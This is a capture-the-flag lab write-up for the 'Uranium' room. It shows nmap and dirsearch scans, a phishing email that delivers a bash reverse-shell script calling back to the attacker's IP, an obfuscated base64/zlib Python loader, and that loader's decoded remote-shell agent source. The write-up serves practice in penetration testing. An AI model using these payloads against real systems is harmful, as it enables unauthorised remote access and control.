# Uranium CTF
![1](1.png)
![2](2.png)

given username : [hakanbey](https://twitter.com/hakanbe40520689)

# solution
Start with nmap.
## nmap
```
$nmap -A -p- -v 10.48.183.87
Starting Nmap 7.95 ( https://nmap.org ) at 2026-09-10 10:31 IST
Nmap scan report for 10.48.183.87
Host is up (0.038s latency).
Not shown: 65532 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 a1:3c:d7:e9:d0:85:40:33:d5:07:16:32:08:63:31:05 (RSA)
|   256 24:81:0c:3a:91:55:a0:65:9e:36:58:71:51:13:6c:34 (ECDSA)
|_  256 c2:94:2b:0d:8e:a9:53:f6:ef:34:db:f1:43:6c:c1:7e (ED25519)
25/tcp open  smtp    Postfix smtpd
| ssl-cert: Subject: commonName=uranium
| Subject Alternative Name: DNS:uranium
| Issuer: commonName=uranium
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2021-04-09T21:40:53
| Not valid after:  2031-04-07T21:40:53
| MD5:   293d:bef3:2fee:6092:c0d7:2a67:ea27:367c
|_SHA-1: 0a0c:26e0:ae3c:723e:538d:3c21:6b40:c84c:f9e7:8fdb
|_smtp-commands: uranium, PIPELINING, SIZE 10240000, VRFY, ETRN, STARTTLS, ENHANCEDSTATUSCODES, 8BITMIME, DSN, SMTPUTF8
|_ssl-date: TLS randomness does not represent time
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Uranium Coin
| http-methods: 
|_  Supported Methods: GET POST OPTIONS HEAD
Service Info: Host:  uranium; OS: Linux; CPE: cpe:/o:linux:linux_kernel
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 23.42 seconds

```

## dirsearch
```
Output File: /home/mayomacam/Documents/tryhackme/uranium-ctf/reports/http_10.48.183.87/_26-09-10_10-31-52.txt

Target: http://10.48.183.87/

[10:31:52] Starting: 
[10:31:53] 403 -  277B  - /.ht_wsr.txt
[10:31:53] 403 -  277B  - /.htaccess.bak1
[10:31:53] 403 -  277B  - /.htaccess.sample
[10:31:53] 403 -  277B  - /.htaccess.save
[10:31:53] 403 -  277B  - /.htaccess.orig
[10:31:53] 403 -  277B  - /.htaccess_extra
[10:31:53] 403 -  277B  - /.htaccess_sc
[10:31:53] 403 -  277B  - /.htaccessOLD2
[10:31:53] 403 -  277B  - /.htaccess_orig
[10:31:53] 403 -  277B  - /.htaccessOLD
[10:31:53] 403 -  277B  - /.htaccessBAK
[10:31:53] 403 -  277B  - /.html
[10:31:53] 403 -  277B  - /.htm
[10:31:53] 403 -  277B  - /.htpasswd_test
[10:31:53] 403 -  277B  - /.httr-oauth
[10:31:53] 403 -  277B  - /.htpasswds
[10:31:59] 200 -  476B  - /assets/
[10:31:59] 301 -  313B  - /assets  ->  http://10.48.183.87/assets/
[10:32:05] 200 -  516B  - /images/
[10:32:05] 301 -  313B  - /images  ->  http://10.48.183.87/images/
[10:32:07] 200 -    6KB - /LICENSE.txt
[10:32:13] 200 -  500B  - /README.txt
[10:32:14] 403 -  277B  - /server-status/
[10:32:14] 403 -  277B  - /server-status

Task Completed
```

## port 80
Start by visiting the site,
![3](3.png)

check source code,
![4](4.png)

and found `#elements` page.
![5](5.png)

And nothing more, with dirsearch report check other links,
![6](6.png)
![7](7.png)
![8](8.png)

Nothing for now.

# solution 1 - user_1.txt
## port 25
we have a username : hakanbey
check it,
![9](9.png)

and next, check for auth but it is disable, so next, send mail to it : [mail-send.py](./mail-send.py)
while also check x link and found something interesting,
![10](10.png)

```
Everyone can send me application files (filename: "application") from my mail account. I open and review all applications one by one in the terminal.
```

this is why my all try to send mail failed, so i try again, while also keep in mind this is phishing mail.
and was able to send mail.
![11](11.png)

Next, let's try to send to send a rev shell script, as we can see from x, that it say that it will review all applications one by one in the terminal.
```
#!/bin/bash

bash -c 'exec bash -i &>/dev/tcp/192.168.130.191/4444 <&1'
```

Let's try to send a new mail.
![12](12.png)

and got first user,
![13](13.png)

and got user_1 flag.

# solution 2 - 
Next start checking things, and found interesting process and check further and found a process running by `hakanbey`
![14](14.png)

```
/usr/bin/python3-Wignore-cimport base64,zlib;exec(zlib.decompress(base64.b64decode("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")))
```

and then decode it using python interpreter,
![15](15.png)

and found python code.
```
import os, sys, tty, pty, shlex, fcntl, errno, struct, signal, termios, select, threading\nsignal.signal(signal.SIGINT, signal.SIG_DFL)\nsignal.signal(signal.SIGQUIT, signal.SIG_DFL)\nnormalize_path = lambda path: os.path.normpath(os.path.expandvars(os.path.expanduser(path)))\n\nif sys.version_info[0] == 2:\n\timport Queue as queue\nelse:\n\timport queue\ntry:\n\timport io\n\tbufferclass = io.BytesIO\nexcept:\n\timport StringIO\n\tbufferclass = StringIO.StringIO\n\nSHELL = \'/bin/bash\'\nNET_BUF_SIZE = 32768\nclass Messenger:\n\tSHELL = 1\n\tRESIZE = 2\n\tEXEC = 3\n\tSTREAM = 4\n\n\tSTREAM_CODE = \'!H\'\n\tSTREAM_BYTES = struct.calcsize(STREAM_CODE)\n\n\tLEN_CODE = \'H\'\n\t_LEN_CODE = \'!\' + LEN_CODE\n\tLEN_BYTES = struct.calcsize(LEN_CODE)\n\n\tTYPE_CODE = \'B\'\n\t_TYPE_CODE = \'!\' + TYPE_CODE\n\tTYPE_BYTES = struct.calcsize(TYPE_CODE)\n\n\tHEADER_CODE = \'!\' + LEN_CODE + TYPE_CODE\n\tMAX_PAYLOAD = (1 << (8 * LEN_BYTES)) - 1 - TYPE_BYTES\n\n\tdef __init__(self, bufferclass):\n\t\tself.len = None\n\t\tself.input_buffer = bufferclass()\n\t\tself.length_buffer = bufferclass()\n\t\tself.message_buffer = bufferclass()\n\n\tdef message(_type, _data):\n\t\tif len(_data) > Messenger.MAX_PAYLOAD:\n\t\t\traise ValueError("Messenger frame payload too large: %d > %d bytes" % (len(_data), Messenger.MAX_PAYLOAD))\n\t\treturn struct.pack(Messenger.HEADER_CODE, len(_data) + Messenger.TYPE_BYTES, _type) + _data\n\tmessage = staticmethod(message)\n\n\tdef feed(self, data):\n\t\tself.input_buffer.write(data)\n\t\tself.input_buffer.seek(0)\n\n\t\twhile True:\n\t\t\tif not self.len:\n\t\t\t\tlen_need = Messenger.LEN_BYTES - self.length_buffer.tell()\n\t\t\t\tdata = self.input_buffer.read(len_need)\n\t\t\t\tself.length_buffer.write(data)\n\t\t\t\tif len(data) != len_need:\n\t\t\t\t\tbreak\n\n\t\t\t\tself.len = struct.unpack(Messenger._LEN_CODE, self.length_buffer.getvalue())[0]\n\t\t\t\tself.length_buffer.seek(0)\n\t\t\t\tself.length_buffer.truncate()\n\t\t\telse:\n\t\t\t\tdata_need = self.len - self.message_buffer.tell()\n\t\t\t\tdata = self.input_buffer.read(data_need)\n\t\t\t\tself.message_buffer.write(data)\n\t\t\t\tif len(data) != data_need:\n\t\t\t\t\tbreak\n\n\t\t\t\tself.message_buffer.seek(0)\n\t\t\t\t_type = struct.unpack(Messenger._TYPE_CODE, self.message_buffer.read(Messenger.TYPE_BYTES))[0]\n\t\t\t\t_message = self.message_buffer.read()\n\n\t\t\t\tself.len = None\n\t\t\t\tself.message_buffer.seek(0)\n\t\t\t\tself.message_buffer.truncate()\n\t\t\t\tyield _type, _message\n\n\t\tself.input_buffer.seek(0)\n\t\tself.input_buffer.truncate()\n\nclass Stream:\n\tdef __init__(self, _id, _session=None):\n\t\tself.id = _id\n\t\tself.max_payload = Messenger.MAX_PAYLOAD - len(_id)\n\t\tself.writebuf = None\n\t\tself.feed_thread = None\n\t\tself._feed_lock = threading.Lock()\n\t\tself.session = _session\n\t\tself.read_closed = True\n\t\tself.write_closed = True\n\t\tself._read = self._write = None\n\t\tself._read, self._write = os.pipe()\n\t\tself.read_closed = False\n\t\tself.write_closed = False\n\n\t\tif self.session is None:\n\t\t\tself.writefunc = lambda data: respond(self.id + data)\n\t\t\tcloexec(self._write)\n\t\t\tcloexec(self._read)\n\t\telse:\n\t\t\tself.writefunc = lambda data: self.session.send(Messenger.message(Messenger.STREAM, self.id + data))\n\n\tdef __lshift__(self, data):\n\t\tself._feed_lock.acquire()\n\t\ttry:\n\t\t\tif self.writebuf is None:\n\t\t\t\tself.writebuf = queue.Queue()\n\t\t\tself.writebuf.put(data)\n\t\t\tif self.feed_thread is None:\n\t\t\t\tself.feed_thread = threading.Thread(target=self.feed, name="feed stream -> " + repr(self.id))\n\t\t\t\tself.feed_thread.start()\n\t\tfinally:\n\t\t\tself._feed_lock.release()\n\n\tdef feed(self):\n\t\twhile True:\n\t\t\tdata = self.writebuf.get()\n\t\t\tif not data:\n\t\t\t\tself.close_write()\n\t\t\t\tbreak\n\t\t\ttry:\n\t\t\t\tos.write(self._write, data)\n\t\t\texcept OSError:\n\t\t\t\tbreak\n\n\tdef fileno(self):\n\t\treturn self._read\n\n\tdef write(self, data):\n\t\twhile len(data) > self.max_payload:\n\t\t\tself.writefunc(data[:self.max_payload])\n\t\t\tdata = data[self.max_payload:]\n\t\tself.writefunc(data)\n\n\tdef close_write(self):\n\t\tif not self.write_closed:\n\t\t\tself.write_closed = True\n\t\t\ttry:\n\t\t\t\tos.close(self._write)\n\t\t\texcept OSError:\n\t\t\t\tpass\n\n\tdef close(self):\n\t\tself.close_read()\n\t\tself.close_write()\n\n\tdef __del__(self):\n\t\tself.close()\n\n\tdef close_read(self):\n\t\tif not self.read_closed:\n\t\t\tself.read_closed = True\n\t\t\ttry:\n\t\t\t\tos.close(self._read)\n\t\t\texcept OSError:\n\t\t\t\tpass\n\n\tdef read(self, n):\n\t\ttry:\n\t\t\tdata = os.read(self._read, n)\n\t\texcept OSError:\n\t\t\treturn "".encode()\n\t\tif not data:\n\t\t\tself.close_read()\n\t\treturn data\n\n\ndef respond(_value, _type=Messenger.STREAM):\n\twlock.acquire()\n\toutbuf.seek(0, 2)\n\toutbuf.write(Messenger.message(_type, _value))\n\tif not pty.STDOUT_FILENO in wlist:\n\t\twlist.append(pty.STDOUT_FILENO)\n\t\tos.write(control_in, "1".encode())\n\twlock.release()\n\ndef cloexec(fd):\n\ttry:\n\t\tflags = fcntl.fcntl(fd, fcntl.F_GETFD)\n\t\tfcntl.fcntl(fd, fcntl.F_SETFD, flags | fcntl.FD_CLOEXEC)\n\texcept:\n\t\tpass\n\nshell_pid, master_fd = pty.fork()\nif shell_pid == pty.CHILD:\n\tos.execl(SHELL, SHELL, \'-i\')\ntry:\n\ttty.setraw(pty.STDIN_FILENO)\nexcept:\n\tpass\ntry:\n\tsignal.signal(signal.SIGCHLD, signal.SIG_IGN)\nexcept:\n\tpass\n\ntry:\n\tstreams = dict()\n\tmessenger = Messenger(bufferclass)\n\toutbuf = bufferclass()\n\tttybuf = bufferclass()\n\n\twlock = threading.Lock()\n\tcontrol_out, control_in = os.pipe()\n\tcloexec(control_out)\n\tcloexec(control_in)\n\n\trlist = [control_out, master_fd, pty.STDIN_FILENO]\n\twlist = []\n\tfor fd in (master_fd, pty.STDIN_FILENO, pty.STDOUT_FILENO, pty.STDERR_FILENO):\n\t\tflags = fcntl.fcntl(fd, fcntl.F_GETFL)\n\t\tfcntl.fcntl(fd, fcntl.F_SETFL, flags | os.O_NONBLOCK)\n\t\tcloexec(fd)\n\n\twhile True:\n\t\ttry:\n\t\t\trfds, wfds, _ = select.select(rlist, wlist, [])\n\t\texcept Exception:\n\t\t\tfor _fdlist in (rlist, wlist):\n\t\t\t\tfor _fd in _fdlist[:]:\n\t\t\t\t\ttry:\n\t\t\t\t\t\tselect.select([_fd], [], [], 0)\n\t\t\t\t\texcept Exception:\n\t\t\t\t\t\t_fdlist.remove(_fd)\n\t\t\tcontinue\n\n\t\tfor readable in rfds:\n\t\t\tif readable is control_out:\n\t\t\t\tos.read(control_out, 1)\n\n\t\t\telif readable is master_fd:\n\t\t\t\ttry:\n\t\t\t\t\tdata = os.read(master_fd, NET_BUF_SIZE)\n\t\t\t\texcept OSError:\n\t\t\t\t\te = sys.exc_info()[1]\n\t\t\t\t\tif e.args and e.args[0] in (errno.EAGAIN, errno.EWOULDBLOCK):\n\t\t\t\t\t\tcontinue\n\t\t\t\t\tdata = \'\'.encode()\n\t\t\t\trespond(data, Messenger.SHELL)\n\t\t\t\tif not data:\n\t\t\t\t\trlist.remove(master_fd)\n\t\t\t\t\ttry:\n\t\t\t\t\t\tos.close(master_fd)\n\t\t\t\t\texcept:\n\t\t\t\t\t\tpass\n\n\t\t\telif readable is pty.STDIN_FILENO:\n\t\t\t\ttry:\n\t\t\t\t\tdata = os.read(pty.STDIN_FILENO, NET_BUF_SIZE)\n\t\t\t\texcept OSError:\n\t\t\t\t\te = sys.exc_info()[1]\n\t\t\t\t\tif e.args and e.args[0] in (errno.EAGAIN, errno.EWOULDBLOCK):\n\t\t\t\t\t\tcontinue\n\t\t\t\t\tdata = None\n\t\t\t\tif not data:\n\t\t\t\t\trlist.remove(pty.STDIN_FILENO)\n\t\t\t\t\tbreak\n\n\t\t\t\tmessages = messenger.feed(data)\n\t\t\t\tfor _type, _value in messages:\n\t\t\t\t\tif _type == Messenger.SHELL:\n\t\t\t\t\t\tttybuf.seek(0, 2)\n\t\t\t\t\t\tttybuf.write(_value)\n\t\t\t\t\t\tif not master_fd in wlist:\n\t\t\t\t\t\t\twlist.append(master_fd)\n\n\t\t\t\t\telif _type == Messenger.RESIZE:\n\t\t\t\t\t\tfcntl.ioctl(master_fd, termios.TIOCSWINSZ, _value)\n\n\t\t\t\t\telif _type == Messenger.EXEC:\n\t\t\t\t\t\tsb = str(Messenger.STREAM_BYTES)\n\t\t\t\t\t\theader_size = 1 + int(sb) * 3\n\t\t\t\t\t\t__type, stdin_stream_id, stdout_stream_id, stderr_stream_id = struct.unpack(\n\t\t\t\t\t\t\t\'!c\' + (sb + \'s\') * 3,\n\t\t\t\t\t\t\t_value[:header_size]\n\t\t\t\t\t\t)\n\t\t\t\t\t\tcmd = _value[header_size:]\n\n\t\t\t\t\t\tif not stdin_stream_id in streams:\n\t\t\t\t\t\t\tstreams[stdin_stream_id] = Stream(stdin_stream_id)\n\t\t\t\t\t\tif not stdout_stream_id in streams:\n\t\t\t\t\t\t\tstreams[stdout_stream_id] = Stream(stdout_stream_id)\n\t\t\t\t\t\tif not stderr_stream_id in streams:\n\t\t\t\t\t\t\tstreams[stderr_stream_id] = Stream(stderr_stream_id)\n\n\t\t\t\t\t\tstdin_stream = streams[stdin_stream_id]\n\t\t\t\t\t\tstdout_stream = streams[stdout_stream_id]\n\t\t\t\t\t\tstderr_stream = streams[stderr_stream_id]\n\n\t\t\t\t\t\trlist.append(stdout_stream)\n\t\t\t\t\t\trlist.append(stderr_stream)\n\n\t\t\t\t\t\tif __type == \'S\'.encode():\n\t\t\t\t\t\t\tpid = os.fork()\n\t\t\t\t\t\t\tif pid == 0:\n\t\t\t\t\t\t\t\tos.dup2(stdin_stream._read, 0)\n\t\t\t\t\t\t\t\tos.dup2(stdout_stream._write, 1)\n\t\t\t\t\t\t\t\tos.dup2(stderr_stream._write, 2)\n\t\t\t\t\t\t\t\tos.execl(\'/bin/sh\', "sh", "-c", cmd)\n\t\t\t\t\t\t\t\tos._exit(1)\n\t\t\t\t\t\t\tstdin_stream.close_read()\n\t\t\t\t\t\t\tstdout_stream.close_write()\n\t\t\t\t\t\t\tstderr_stream.close_write()\n\n\t\t\t\t\t\telif __type == \'P\'.encode():\n\t\t\t\t\t\t\tdef run(stdin_stream, stdout_stream, stderr_stream):\n\t\t\t\t\t\t\t\ttry:\n\t\t\t\t\t\t\t\t\texec(cmd, globals(), locals())\n\t\t\t\t\t\t\t\texcept:\n\t\t\t\t\t\t\t\t\tstderr_stream << (str(sys.exc_info()[1]) + "\\n").encode()\n\t\t\t\t\t\t\t\tstdin_stream.close_read()\n\t\t\t\t\t\t\t\tstdin_stream << "".encode()\n\t\t\t\t\t\t\t\tstreams.pop(stdin_stream.id, None)\n\t\t\t\t\t\t\t\tstdout_stream << "".encode()\n\t\t\t\t\t\t\t\tstderr_stream << "".encode()\n\t\t\t\t\t\t\tthreading.Thread(target=run, args=(stdin_stream, stdout_stream, stderr_stream)).start()\n\n\t\t\t\t\t# Incoming streams\n\t\t\t\t\telif _type == Messenger.STREAM:\n\t\t\t\t\t\tstream_id, data = _value[:Messenger.STREAM_BYTES], _value[Messenger.STREAM_BYTES:]\n\t\t\t\t\t\ttarget_stream = streams.get(stream_id)\n\t\t\t\t\t\tif target_stream is not None:\n\t\t\t\t\t\t\ttarget_stream << data\n\t\t\t\t\t\t\tif not data:\n\t\t\t\t\t\t\t\tstreams.pop(stream_id, None)\n\n\t\t\t# Outgoing streams\n\t\t\telse:\n\t\t\t\tdata = readable.read(NET_BUF_SIZE)\n\t\t\t\treadable.write(data)\n\t\t\t\tif not data:\n\t\t\t\t\trlist.remove(readable)\n\t\t\t\t\tdel streams[readable.id]\n\n\t\telse:\n\t\t\tfor writable in wfds:\n\n\t\t\t\tif writable is pty.STDOUT_FILENO:\n\t\t\t\t\tsendbuf = outbuf\n\t\t\t\t\twlock.acquire()\n\n\t\t\t\telif writable is master_fd:\n\t\t\t\t\tsendbuf = ttybuf\n\n\t\t\t\ttry:\n\t\t\t\t\tsent = os.write(writable, sendbuf.getvalue())\n\t\t\t\texcept OSError:\n\t\t\t\t\te = sys.exc_info()[1]\n\t\t\t\t\tif not (e.args and e.args[0] in (errno.EAGAIN, errno.EWOULDBLOCK)):\n\t\t\t\t\t\twlist.remove(writable)\n\t\t\t\t\tif sendbuf is outbuf:\n\t\t\t\t\t\twlock.release()\n\t\t\t\t\tcontinue\n\n\t\t\t\tsendbuf.seek(sent)\n\t\t\t\tremaining = sendbuf.read()\n\t\t\t\tsendbuf.seek(0)\n\t\t\t\tsendbuf.truncate()\n\t\t\t\tsendbuf.write(remaining)\n\t\t\t\tif not remaining:\n\t\t\t\t\twlist.remove(writable)\n\t\t\t\tif sendbuf is outbuf:\n\t\t\t\t\twlock.release()\n\t\t\tcontinue\n\t\tbreak\nexcept:\n\t_, e, t = sys.exc_info()\n\timport traceback\n\ttraceback.print_exc()\n\ttraceback.print_stack()\ntry:\n\tos.close(master_fd)\nexcept:\n\tpass\nos._exit(0)
```










thm{2aa50e58fa82244213d5438187c0da7c}
